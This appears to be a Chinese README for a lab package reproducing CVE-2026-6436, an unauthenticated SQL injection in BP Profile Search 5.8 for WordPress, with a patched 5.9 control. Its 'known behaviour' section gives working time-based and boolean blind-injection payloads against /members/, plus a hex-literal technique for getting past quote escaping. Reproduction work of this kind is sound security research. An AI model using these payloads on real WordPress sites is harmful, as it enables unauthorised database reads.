# BP Profile Search (WordPress plugin) 5.8 漏洞复现交付

WordPress 7.2 + BuddyPress 14.5.7 + BP Profile Search 5.8（漏洞）与 5.9（修复对照）单容器最小复现环境，用于 CVE-2026-6436（未认证 SQL 注入，CWE-89）。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-6436 | PASS | 3164 | evidence/CVE-2026-6436.pcap | poc/cve-2026-6436.py | REPORT-CVE-2026-6436.md | unauth POST /members/ bps_form=7&groups_match_any[]=...: SLEEP(2)=4.06s vs benign=0.07s, 5.9 control SLEEP(2)=0.08s; boolean oracle extracted wp_options.bps_secret_marker='BPS58-SQLI-MARK-2026' (expected 'BPS58-SQLI-MARK-2026'); 5.9 drops the same payloads (ctype_digit) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 交付物

- 镜像：`bp-profile-search:5.8`（构建时命名为 `<image_prefix>/bp-profile-search:5.8`）
  - digest：`sha256:1b7ea2135ea9a95b6d24a93242a9de87c46ee3c62d438a34583b882172fdb81c`
  - 导出 tar：`bp-profile-search_5.8.tar`（884,085,248 字节，sha256 `b3584a03f0cda10ed12933d8c56b477f7210fc2b5107b62e9729f3cdb4e7693b`；校验和以 `MANIFEST.json` 的 `image.tar_sha256`/`tar_bytes` 为准）
- PoC：`poc/cve-2026-6436.py`（末行 `REPRO_VERDICT: PASS ...`）
- 报告：`REPORT-CVE-2026-6436.md`
- 证据：`evidence/CVE-2026-6436.pcap`（3164 帧；nonce `RV-7abed4cf1fe4979378535efb`；`evidence/SHA256SUMS`、`evidence/MAP.tsv`）
- 扩展检索候选：`docs/CVE-2026-6436-nvd-candidates.md`（命中 4，候选 3，全部 skipped，已选 0）

## 导入与启动

```bash
docker load -i bp-profile-search_5.8.tar
# 容器 80 端口 = BP Profile Search 5.8（漏洞实例，DB wordpress_vuln）
# 容器 8080 端口 = BP Profile Search 5.9（修复对照，DB wordpress_fixed）
docker run -d --name bps-lab \
  -p 127.0.0.1:28080:80 -p 127.0.0.1:28081:8080 \
  bp-profile-search:5.8
```

首次启动会自动初始化 MariaDB（容器内 `/var/lib/mysql`）、安装两套 WordPress + BuddyPress + BPS 站点（约 15-30 秒）。就绪后 `curl --noproxy '*' http://127.0.0.1:28080/members/` 返回 200。停止：`docker rm -f bps-lab`。

- 端口：容器 80 → 宿主 28080（5.8 漏洞）；容器 8080 → 宿主 28081（5.9 修复对照）。
- 站点 URL 由请求 Host 派生（`wp-config.php`），任意宿主端口映射均可。

## 默认凭据（仅限实验环境）

- WordPress 管理员：`admin` / `Admin-Passw0rd!2026`
- 普通成员：`alice`（显示名 `Alice Member`）、`bob`（显示名 `Bob Member`） / `Member-Passw0rd!2026`
- 可由环境变量覆盖：`BPS_ADMIN_PASS`、`BPS_USER_PASS`、`BPS_MARKER`

## 预置数据

- BuddyPress 组件：activity、members、settings、xprofile、notifications、groups；目录页 `/members/` 为 page id=5。
- 公开组 `Lab Public Group`（id=1，成员 user 1 admin、user 2 alice，均 confirmed）。
- BP Profile Search 搜索表单 id=7（标题 `Member Directory Group Search`，字段 `groups` / filter `match_any`，action=成员目录页）。
- DB 专有标记：`wp_options.bps_secret_marker = BPS58-SQLI-MARK-2026`（不出现在任何页面，仅用于盲注读出验证）。

## 验证方式

```bash
# PoC 直跑（漏洞 5.8 在 28080；对照 5.9 默认取 target 端口 +1）
REPRO_NONCE=manual-run-0001 python3 poc/cve-2026-6436.py --target http://127.0.0.1:28080 --json

# 验证器一体化抓包 + 回写 MANIFEST
bash <kit>/scripts/repro-verify.sh poc/cve-2026-6436.py \
  --target http://127.0.0.1:28080 --cve CVE-2026-6436 --project . \
  --capture-filter "tcp port 28080 or tcp port 28081" --iface lo \
  --max-secs 180 --timeout 120 --force --update-manifest

# 交付门禁
bash <kit>/scripts/delivery-check.sh .
```

## 已知现象

- 注入：`POST /members/`，`bps_form=7&groups_match_any[]=999) OR SLEEP(2)-- -` → 5.8 响应约 4.06 s（组内 2 行 × 2 s），对照合法值 `1` 约 0.07 s；5.9 对同一 payload 约 0.08 s（`ctype_digit()` 丢弃非数字值）。
- 布尔盲注：`999) OR (SELECT IF(<条件>,1,0))=1-- -`，条件真时成员目录列出 `Alice Member`，条件假时显示 "Sorry, no members were found."；据此逐字符二分可读出 `wp_options.bps_secret_marker`。
- WordPress `wp_magic_quotes()` 会给请求值中的引号加反斜杠，注入条件使用十六进制字面量（`0x…`）书写，不依赖引号。
- 成员目录依赖用户 `last_activity`（BuddyPress 默认按 active 排序），entrypoint 已为预置用户写入。

## 安全声明

- 本镜像的默认口令为公开弱口令，仅供本地漏洞复现实验使用；**严禁将端口暴露到公网或不可信网络**，也不要部署到生产环境。
- 容器内数据库仅监听 127.0.0.1；启动时请把端口绑定到 `127.0.0.1`（如上例），测试完 `docker rm -f bps-lab`。
- 镜像不包含任何真实凭据、密钥或生产数据。

## 边界

- 仅验证 `groups` 字段的 `match_any` 路径（`match_single` 在 5.8 中为同一漏洞分支，未单独抓包）。
- 仅覆盖无 HTTPS、无缓存/安全插件的默认 WordPress + BuddyPress 配置。
- 扩展检索（NVD/CVE.org，通道 `cveorg`）：命中 4、候选 3、已选 0（其余为其他产品或 AV:N 不满足），无追加复现；细节见 `docs/CVE-2026-6436-nvd-candidates.md`。
- 详细判定依据、逐项对照与未测部分见 `REPORT-CVE-2026-6436.md`。
